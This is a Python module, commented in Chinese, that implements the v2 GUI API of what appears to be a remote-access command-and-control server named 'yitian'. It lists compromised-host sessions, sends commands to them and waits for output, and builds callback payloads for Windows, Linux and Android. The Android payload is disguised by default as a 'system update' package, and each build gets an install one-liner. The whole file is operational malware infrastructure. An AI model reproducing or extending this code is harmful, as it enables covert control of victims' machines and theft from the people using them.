# -*- coding: utf-8 -*-
"""v2 图形界面接口：/api/v2/* 与 _v2_session / _v2_state / _v2_index。"""
import base64
import hashlib
import hmac
import io
import ipaddress
import json
import os
import re
import select
import shutil
import socket
import struct
import threading
import time
import urllib.parse
import zipfile

from ...common import codec
from ...common.protocol import MSG_STREAM, envelope, now_ms
from .common import (BodyError, SERVER_DIR, _classify_payload, _confine,
                     _ct_eq, _int, _jsonable, _local_ips, _payload_sizes,
                     _tag8, _txt, _v2_caps_for, _v2_command_groups, _v2_commands)


class V2RoutesMixin:
    def _route_v2(self, h, method, path, qs):
        srv = self.server

        if path == "/api/v2" or path == "/api/v2/":
            return h._send(200, self._v2_index())

        if path == "/api/v2/state":
            # 一屏所需的全部状态，给「连上就能画」的客户端用。
            return h._send(200, self._v2_state(srv))

        if path == "/api/v2/sessions":
            return h._send(200, {"sessions": [
                self._v2_session(s) for s in srv.registry.all()]})

        if path.startswith("/api/v2/sessions/"):
            parts = path.split("/")
            sid = parts[4] if len(parts) > 4 else ""
            sess = srv.registry.get(sid)
            if not sess:
                raise KeyError("会话不存在: " + sid)
            if method == "DELETE":
                srv.registry.remove(sid, "operator kill")
                srv.store.mark_dead(sid)
                return h._send(200, {"ok": True, "id": sid})
            return h._send(200, self._v2_session(sess))

        if path == "/api/v2/commands":
            # 能力清单。GUI 靠它决定「这台机器上哪些按钮该亮」。
            # 不同载荷轨支持的命令差得很远（C# 94 条，Python 48 条），
            # 前端拿一份统一列表去渲染，点下去才发现不支持，体验很差。
            return h._send(200, {"commands": _v2_commands(),
                                 "groups": _v2_command_groups()})

        if path == "/api/v2/task" and method == "POST":
            # 下发命令。和 /api/task 的差别是支持 wait：
            # wait>0 时同步等到任务结束再把输出一起返回，省掉前端
            # 「发一条、轮询 N 次、再取输出」这三步。
            body = h._body()
            sid = body.get("session")
            cmd = body.get("cmd")
            if not sid or not cmd:
                return h._send(400, {"error": "缺少 session / cmd"})
            args = body.get("args") or {}
            if not isinstance(args, dict):
                return h._send(400, {"error": "args 必须是对象"})
            if "data_b64" in args:
                try:
                    args = dict(args)
                    args["data"] = base64.b64decode(args.pop("data_b64"))
                except Exception as exc:
                    return h._send(400, {"error": "data_b64 解码失败: %s" % exc})
            tid = srv.task(sid, cmd, args)
            wait = _int(body.get("wait"), 0, 0, 300)
            if wait <= 0:
                return h._send(200, {"task_id": tid, "session": sid,
                                     "cmd": cmd, "status": 0})
            from .. import transfer
            try:
                status, out = transfer._wait_task(srv, tid, timeout=wait)
            except transfer.TransferError as exc:
                # 等超时了。这里仍然回 200 而不是 4xx：任务本身是下发成功的，
                # 只是还没回结果，GUI 拿 done=False 自己决定要不要继续轮询。
                # 回 4xx 会让前端以为「命令没发出去」，重复下发同一条命令。
                return h._send(200, {"task_id": tid, "session": sid, "cmd": cmd,
                                     "status": 1, "output": "",
                                     "done": False, "error": str(exc)})
            return h._send(200, {"task_id": tid, "session": sid, "cmd": cmd,
                                 "status": status, "output": _txt(out),
                                 "done": status in (2, 3)})

        if path == "/api/v2/tasks":
            sid = (qs.get("session") or [None])[0] or None
            lim = _int((qs.get("limit") or ["100"])[0], 100, 1, 1000)
            with_out = (qs.get("output") or ["0"])[0] in ("1", "true", "yes")
            rows = srv.store.list_tasks(sid, limit=lim, with_output=with_out)
            for t in rows:
                if with_out and t.get("output"):
                    t["output"] = _txt(t["output"])
            return h._send(200, {"tasks": [_jsonable(t) for t in rows]})

        if path.startswith("/api/v2/tasks/"):
            tid = _int(path.rsplit("/", 1)[-1], 0)
            t = srv.store.get_task(tid)
            if not t:
                raise KeyError("任务不存在: " + str(tid))
            t["output"] = _txt(t.get("output"))
            if isinstance(t.get("args"), (bytes, bytearray, memoryview)):
                try:
                    t["args"] = codec.unpack(bytes(t["args"]))
                except Exception:
                    t["args"] = {}
            return h._send(200, _jsonable(t))

        if path == "/api/v2/builds":
            if method == "GET":
                return h._send(200, {"builds": srv.store.list_builds()})
            body = h._body()
            if not isinstance(body, dict):
                return h._send(400, {"error": "请求体必须是 JSON 对象"})
            # 先卡类型再取 .strip()。传 {"host": 123} 时 123 没有 strip，
            # 会抛 AttributeError 落到外层通用 except 变成 500，
            # 调用方看到的是"服务器出错"而不是"你参数传错了"。
            for k in ("host", "name", "lang", "icon", "pkg", "label"):
                v = body.get(k)
                if v is not None and not isinstance(v, str):
                    return h._send(400, {"error": "%s 必须是字符串" % k})
            prep_err = self._v2_prepare_build(srv, body)
            if prep_err:
                return h._send(404, {"error": prep_err})
            lang = (body.get("lang") or "cs").strip().lower()
            if lang == "cs":
                from ..cs_builder import build_cs
                body.setdefault("icon", "")
                body.setdefault("console", False)
                result = build_cs(srv, body)
                self.cancel_pending_for(result.get("name") or body.get("name") or "")
                self._attach_oneliner(h, result, "windows", body)
                return h._send(200, _jsonable(result))
            if lang == "apk":
                from ..android_builder import build_apk
                body.setdefault("pkg", "com.android.systemupdate")
                body.setdefault("label", "系统更新")
                result = build_apk(srv, body)
                self.cancel_pending_for(result.get("name") or body.get("name") or "")
                self._attach_oneliner(h, result, "android", body)
                return h._send(200, _jsonable(result))
            if lang in ("linux", "sh", "elf"):
                from ..linux_builder import build_linux
                result = build_linux(srv, body)
                self.cancel_pending_for(result.get("name") or body.get("name") or "")
                self._attach_oneliner(h, result, "linux", body)
                return h._send(200, _jsonable(result))
            return h._send(400, {"error": "未知 lang=%s，可选 cs / linux / apk" % lang})

        if path == "/api/v2/stats":
            return h._send(200, self._v2_state(srv)["stats"])

        raise KeyError("未知接口: %s" % path)

    def _v2_prepare_build(self, srv, body):
        if not (body.get("host") or "").strip():
            body["host"] = srv.cfg.get("default_payload_host") or ""
        return self._apply_reuse_build(srv, body)

    # -------------------------------------------------------- v2 图形界面 --
    def _v2_session(self, s):
        """把一个会话摊平成 GUI 直接能用的形状。

        比 info() 多三样东西：
          * host_label   —— 人看的名字。主机名和用户名都为空时（APK 早期
                            版本、刚注册还没上报 env）显示成「未知主机」，
                            而不是让表格里出现一行空白。
          * idle_ms      —— 距上次心跳多久。GUI 拿它上色，比自己去减
                            时间戳省事，也避免客户端时钟不准算出负数。
          * can          —— 这台机器支持哪些能力。前端据此禁用按钮，
                            不用先发一条命令再吃一个「未知命令」。
        """
        d = _jsonable(s.info())
        d["host_label"] = (s.hostname or s.ip or "未知主机")
        if s.username:
            # C# 上报的 username 已经是「域\用户」；工作机组里域就等于主机名，
            # 1.0.1 线上因此出现过 DESKTOP-XXX\DESKTOP-XXX\user 这种重复前缀。
            uname = str(s.username)
            d["host_label"] = uname if "\\" in uname else "%s\\%s" % (
                s.hostname or s.ip, uname)
        d["idle_ms"] = max(0, now_ms() - (s.last_seen or 0))
        d["alive"] = bool(s.alive)
        d["can"] = _v2_caps_for(s)
        return d

    def _v2_state(self, srv):
        """一屏所需的全部状态，一个响应给完。

        图形界面刚连上时最想要的就是这个：有多少会话、哪些活着、
        最近跑了什么、统计数字。原来得连打 /api/sessions、/api/tasks、
        /api/stats 三个接口，任何一次失败页面就是半截的。
        """
        sessions = srv.registry.all()
        alive = [s for s in sessions if s.alive]
        tasks = srv.store.list_tasks(None, limit=50)
        return {
            "server": self.cfg.server_name,
            "ts": now_ms(),
            "sessions": [self._v2_session(s) for s in sessions],
            "tasks": [_jsonable(t) for t in tasks],
            "stats": {
                "sessions": len(sessions),
                "alive": len(alive),
                "builds": len(srv.store.list_builds()),
                "tasks": srv.store.count_tasks(),
                "ts": now_ms(),
            },
            "ports": {"tcp": self.cfg.tcp_port,
                      "http": self.cfg.http_port,
                      "api": self.cfg.api_port},
        }

    def _v2_index(self):
        """端点自述。接入方 GET 一下就知道有什么、怎么调。

        写这个的动机很实际：图形界面不是我写的，对方拿到一个空接口
        列表只能来问。把端点、方法、参数、返回字段都摆在这里，
        接入方照着拼就行，也不用担心文档和代码不同步——它就是代码。
        """
        return {
            "api": "yitian",
            "version": 2,
            "server": self.cfg.server_name,
            "auth": "Authorization: Bearer <token>",
            "endpoints": [
                {"method": "GET", "path": "/api/v2",
                 "desc": "本清单"},
                {"method": "GET", "path": "/api/v2/state",
                 "desc": "一屏全量状态：会话 + 最近任务 + 统计",
                 "returns": ["server", "ts", "sessions", "tasks", "stats", "ports"]},
                {"method": "GET", "path": "/api/v2/sessions",
                 "desc": "会话列表",
                 "returns": ["sessions[]"]},
                {"method": "GET", "path": "/api/v2/sessions/<id>",
                 "desc": "单个会话详情"},
                {"method": "DELETE", "path": "/api/v2/sessions/<id>",
                 "desc": "踢掉会话（只摘出列表，不影响目标机上的进程）"},
                {"method": "GET", "path": "/api/v2/commands",
                 "desc": "命令清单与分组，含每条命令属于哪个载荷轨",
                 "returns": ["commands", "groups"]},
                {"method": "POST", "path": "/api/v2/task",
                 "desc": "下发命令",
                 "body": {"session": "会话 id", "cmd": "命令名",
                          "args": "参数对象，可选",
                          "wait": "0~300 秒，>0 时同步等结果"},
                 "returns": ["task_id", "session", "cmd", "status", "output"]},
                {"method": "GET", "path": "/api/v2/tasks?session=&limit=&output=1",
                 "desc": "任务列表"},
                {"method": "GET", "path": "/api/v2/tasks/<id>",
                 "desc": "单个任务详情，含输出正文"},
                {"method": "GET", "path": "/api/v2/builds",
                 "desc": "构建记录"},
                {"method": "POST", "path": "/api/v2/builds",
                 "desc": "生成载荷",
                 "body": {"lang": "cs | linux | apk", "host": "回连域名或 IP",
                          "port": "回连端口", "name": "产物名"}},
                {"method": "GET", "path": "/api/v2/stats",
                 "desc": "只要统计数字"},
            ],
            "events": {
                "transport": "WebSocket",
                "path": "/ws?token=<token>",
                "kinds": ["hello", "session_new", "session_lost",
                          "session_update", "task_new", "task_output", "task_done"],
                "note": "消息格式 {kind, data}，与 v1 控制台共用同一条推送通道",
            },
            "notes": [
                "所有时间戳是毫秒",
                "CORS 默认仅同源；跨域调用需在 server.json 配 cors_origins 白名单，"
                "鉴权只认 Bearer token，不带 token 一律 401",
                "任务 status: 0=排队 1=已下发 2=成功 3=失败",
            ],
        }
